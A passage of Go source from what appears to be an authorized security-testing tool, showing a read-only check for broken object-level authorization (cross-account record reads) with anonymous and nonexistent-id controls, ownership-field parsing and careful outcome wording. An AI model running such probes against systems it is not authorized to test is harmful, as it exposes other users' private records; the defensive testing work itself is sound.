			return rec, fmt.Errorf("proof: reading the asking session: %v", err)
		}
		sess = v
		hdr[v.header] = v.value
	}
	if len(hdr) == 0 {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: proof.bola needs the session that should not see the object (--session-a)")
	}

	asA, err := p.getWith(ctx, t.URL, GetOptions{Headers: hdr})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the request as the other account failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Request = ProofRequest{Method: "GET", URL: t.URL, Note: "as an account that does not own the record"}
	rec.Response = proofResponse(asA)
	rec.Replay = "curl -sSi -H " + shQuote(hdrName(hdr)+": <session A>") + " " + shQuote(t.URL)
	if asA.Status >= 500 {
		// A server error is not a refusal. Calling it "not handed over" would
		// score a vulnerable endpoint as safe whenever the target breaks on our
		// request shape, which is the false negative this tool exists to avoid.
		rec.Outcome = OutcomeInconclusive
		rec.Observed = fmt.Sprintf("the other account got %d: the server failed the request instead of refusing it, so this run cannot tell an access-control decision from a broken endpoint", asA.Status)
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	}
	if asA.Status != 200 {
		rec.Outcome = OutcomeNoEffect
		rec.Observed = fmt.Sprintf("the other account got %d%s, so the record was not handed over", asA.Status, locationSuffix(asA))
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	}

	anon, err := p.get(ctx, t.URL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the anonymous control failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "GET", URL: t.URL, Note: "anonymous, no session"}
	rec.ControlRes = proofResponse(anon)
	if anon.Status == 200 && anon.Body == asA.Body {
		rec.Outcome = OutcomeNoEffect
		rec.Observed = "the object answers the same bytes with no session at all, so it is public by design; readable is not leaked"
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	}

	owners := ownerValues(asA.Body)
	if len(owners) == 0 {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = fmt.Sprintf("the answer is %d and is not public, but the body carries no ownership field (looked for %s), so nothing ties this record to the victim; an object's own id is not an owner", asA.Status, strings.Join(ownershipFields, ", "))
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	}
	matchesSelf, matchesVictim := false, false
	for _, v := range owners {
		if strings.EqualFold(v, sess.self) {
			matchesSelf = true
		}
		if strings.EqualFold(v, victim) {
			matchesVictim = true
		}
	}
	// Whose record is this, relative to who is asking? Without the asking
	// account's own identifier the class cannot tell a leak from a user reading
	// their own object, and guessing that would store a high finding on a
	// request that broke nothing.
	if sess.self == "" {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = fmt.Sprintf("the body names %s as the owner, but the session file does not say which account is asking, so a leak cannot be told apart from this account reading its own record; add a line \"X-Eino-Self: <the account's own id>\" to the session file", quoteList(owners))
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	}
	if matchesSelf {
		rec.Outcome = OutcomeNoEffect
		rec.Observed = fmt.Sprintf("the record that came back belongs to the asking account itself (ownership values in the body: %s), so this is not a cross-user read however the path is shaped", quoteList(owners))
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	}
	if !matchesVictim {
		// A wrong --value must never read as a clean result: that is the one
		// outcome a typo must not produce, because the operator would score a
		// real leak as a miss and go looking for a bug in the class instead.
		rec.Outcome = OutcomeInconclusive
		rec.Observed = fmt.Sprintf("the body names %s as the owner, which is neither the victim you named (%q) nor the asking account (%q), so this record was not tied to the victim; check --value against the owner field the body uses", quoteList(owners), victim, sess.self)
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	}

	// Varying the last path segment only tests anything when that segment is
	// what identifies the record. An endpoint whose path carries no id answers
	// the same body whatever you put there, and calling that a leak is exactly
	// the false positive this guard exists to stop.
	pathID := lastPathSegment(t.URL)
	if pathID == "" {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = fmt.Sprintf("the body names %s as the owner, but the path has no id segment to vary, so an id that cannot exist cannot be tested here", quoteList(owners))
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	}
	if field := strings.TrimSpace(t.IDField); field != "" {
		got, ok := jsonField(asA.Body, field)
		if !ok {
			rec.Outcome = OutcomeInconclusive
			rec.Observed = fmt.Sprintf("--id-field %q was given but the body has no such field, so the record cannot be tied to the id that was asked for; fields present: %s", field, jsonKeys(asA.Body))
			rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
			return rec, nil
		}
		rec.IDFieldUsed = field
		if !strings.EqualFold(strings.TrimSpace(got), pathID) {
			rec.Outcome = OutcomeInconclusive
			rec.Observed = fmt.Sprintf("the body's %s is %q but the path asked for %q, so this record is not the one the id in the path names; check --id-field", field, got, pathID)
			rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
			return rec, nil
		}
	} else if matches := fieldsMatching(asA.Body, pathID); len(matches) == 1 {
		// One field in the body carries the id the path asked for: that is the
		// tie, and the record says it was inferred rather than named.
		rec.IDFieldUsed = matches[0]
		rec.Inferred = true
	} else if len(matches) > 1 {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = fmt.Sprintf("the body has more than one field equal to the path segment %q (%s), so the id field cannot be inferred; name it with --id-field", pathID, strings.Join(matches, ", "))
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	} else if !bodyNames(asA.Body, pathID) {
		// Say only what was seen. The endpoint may well select by the path; the
		// body simply does not echo the id, and this tool cannot tell the two
		// apart, so the sentence must not claim it knows which.
		rec.Outcome = OutcomeInconclusive
		rec.Observed = fmt.Sprintf("the body names %s as the owner, but it does not echo the path segment %q, so this tool cannot tie the record to the id it asked for, and varying that segment would not show whether the endpoint answers by id; if the object id lives in a field, name it with --id-field (fields present: %s)", quoteList(owners), pathID, jsonKeys(asA.Body))
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	}
	bogusURL := bogusIDURL(t.URL, pathID, p.marker())
	bogus, err := p.getWith(ctx, bogusURL, GetOptions{Headers: hdr})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the request for an id that cannot exist failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	if bogus.Status == 200 && bogus.Body == asA.Body {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = fmt.Sprintf("an id that cannot exist answered the same bytes with %d, so this endpoint answers every id with the same body and the match proves nothing", bogus.Status)
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	}

	tied := fmt.Sprintf("the path segment %q appears in the body", pathID)
	if rec.IDFieldUsed != "" {
		how := "named with --id-field"
		if rec.Inferred {
			how = "inferred from the body"
		}
		tied = fmt.Sprintf("the body's %s is %q, the id in the path (%s)", rec.IDFieldUsed, pathID, how)
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("the account %q received the record owned by %q with 200, the body names %s as the owner, %s, an anonymous request did not get those bytes, and an id that cannot exist answered %d instead", sess.self, victim, quoteList(owners), tied, bogus.Status)
	rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
	return rec, nil
}

// ownershipFields are the field names that denote whose record this is, in a
// fixed precedence: an owner or a username designates ownership, an email
// identifies a person. The order is fixed and the list is never iterated as a
// map, because a class whose verdict depends on map order gives a different
// answer on the next run, and a proof that changes its mind is worse than a
// wrong one: nobody can catch it.
var ownershipFields = []string{
	"owner", "username", "user", "user_id", "userid", "account", "account_id",
	"accountid", "created_by", "createdby", "seller", "customer", "email",
}

// ownerValues returns every ownership value in the body, in the precedence
// order above and without duplicates. Every value is kept: a body that carries
// both an owner and an email has two ways of naming the same person, and a
// class that looks at only one of them will disagree with itself.
func ownerValues(body string) []string {
	var v any
	if err := json.Unmarshal([]byte(body), &v); err != nil {
		return nil
	}
	found := map[string]string{} // field -> value
	var walk func(any)
	walk = func(node any) {
		switch n := node.(type) {
		case map[string]any:
			for k, val := range n {
				lk := strings.ToLower(k)
				for _, f := range ownershipFields {
					if lk != f {
						continue
					}
					switch vv := val.(type) {
					case string:
						if strings.TrimSpace(vv) != "" {
							if _, seen := found[f]; !seen {
								found[f] = strings.TrimSpace(vv)
							}
						}
					case float64:
						if _, seen := found[f]; !seen {
							found[f] = fmt.Sprintf("%d", int64(vv))
						}
					}
				}
			}
			for _, val := range n {
				walk(val)
			}
		case []any:
			for _, val := range n {
				walk(val)
			}
		}
	}
	walk(v)
	out := make([]string, 0, len(found))
	for _, f := range ownershipFields {
		if val, ok := found[f]; ok {
			dup := false
			for _, o := range out {
				if strings.EqualFold(o, val) {
					dup = true
					break
				}
			}
			if !dup {
				out = append(out, val)
			}
		}
	}
	return out
}

// quoteList renders the ownership values for a sentence.
func quoteList(vals []string) string {
	q := make([]string, 0, len(vals))
	for _, v := range vals {
		q = append(q, strconv.Quote(v))
	}
	return strings.Join(q, ", ")
}

// fieldsMatching returns, sorted, the field names whose value equals the given
// identifier. Exactly one is an inference this tool can stand behind; more than
// one is a body that does not say which field is the id, and guessing there
// would be the same mistake as guessing the owner.
func fieldsMatching(body, id string) []string {
	var m map[string]any
	if err := json.Unmarshal([]byte(body), &m); err != nil {
		return nil
	}
	var out []string
	for k, v := range m {
		var val string
		switch vv := v.(type) {
		case string:
			val = strings.TrimSpace(vv)
		case float64:
			val = fmt.Sprintf("%d", int64(vv))
		default:
			continue
		}
		if val != "" && strings.EqualFold(val, id) {
			out = append(out, k)
		}
	}
	sort.Strings(out)
	return out
}

// jsonField returns the value of one named field, at any depth, as a string.
func jsonField(body, field string) (string, bool) {
	var v any
	if err := json.Unmarshal([]byte(body), &v); err != nil {
		return "", false
	}
	var walk func(any) (string, bool)
	walk = func(node any) (string, bool) {
		switch n := node.(type) {
		case map[string]any:
			for k, val := range n {
				if strings.EqualFold(k, field) {
					switch vv := val.(type) {
					case string:
						return strings.TrimSpace(vv), true
					case float64:
						return fmt.Sprintf("%d", int64(vv)), true
					}
				}
			}
			for _, val := range n {
				if got, ok := walk(val); ok {
					return got, true
				}
			}
		case []any:
			for _, val := range n {
				if got, ok := walk(val); ok {
					return got, true
				}
			}
		}
		return "", false
	}
	return walk(v)
}

// jsonKeys lists the field names at the top level of a body, sorted, so a
// record can tell an operator which field to name.
func jsonKeys(body string) string {
	var m map[string]any
	if err := json.Unmarshal([]byte(body), &m); err != nil {
		return "the body is not a JSON object"
	}
	keys := make([]string, 0, len(m))
	for k := range m {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	if len(keys) == 0 {
		return "the object has no fields"
	}
	return strings.Join(keys, ", ")
}

// lastPathSegment is the identifier a REST path ends with, which is the victim
// in the usual shape /things/<id>.
func lastPathSegment(raw string) string {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil {
		return ""
	}
	path := strings.TrimSuffix(u.Path, "/")
	if path == "" {
		return ""
	}
	i := strings.LastIndex(path, "/")
	return path[i+1:]
}

// bodyNames says whether the body carries the identifier as its own token, so
// "u1" does not match inside "u10".
func bodyNames(body, id string) bool {
	if id == "" {
		return false
	}
	needle := strings.ToLower(id)
	lower := strings.ToLower(body)
	for from := 0; ; {
		i := strings.Index(lower[from:], needle)
		if i < 0 {
			return false
		}
		start := from + i
		end := start + len(needle)
		before := byte(' ')
		after := byte(' ')
		if start > 0 {
			before = lower[start-1]
		}
		if end < len(lower) {
			after = lower[end]
		}
		if !isWordByte(before) && !isWordByte(after) {
			return true
		}
		from = start + 1
	}
}

func isWordByte(b byte) bool {
	return b == '_' || b == '-' || (b >= '0' && b <= '9') || (b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z')
}

// bogusIDURL swaps the victim's identifier for one that cannot exist, keeping
// the shape of the path so the endpoint answers as it would for a real miss.
func bogusIDURL(raw, victim, marker string) string {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil {
		return raw
	}
	path := strings.TrimSuffix(u.Path, "/")
	i := strings.LastIndex(path, "/")
	if i < 0 {
		return raw
	}
	replacement := victim + "-none-" + marker
	if _, aerr := parseIntStrict(victim); aerr == nil {
		// A numeric id needs a numeric miss, or the route does not even match.
		replacement = "9" + marker
	}
	u.Path = path[:i+1] + replacement
	return u.String()
}

// parseIntStrict accepts only a plain decimal, so "u1" is not treated as a number.
func parseIntStrict(s string) (int64, error) {
	if s == "" {
		return 0, fmt.Errorf("empty")
	}
	var n int64
	for i := 0; i < len(s); i++ {
		if s[i] < '0' || s[i] > '9' {
			return 0, fmt.Errorf("not a number")
		}
		n = n*10 + int64(s[i]-'0')
	}
	return n, nil
}
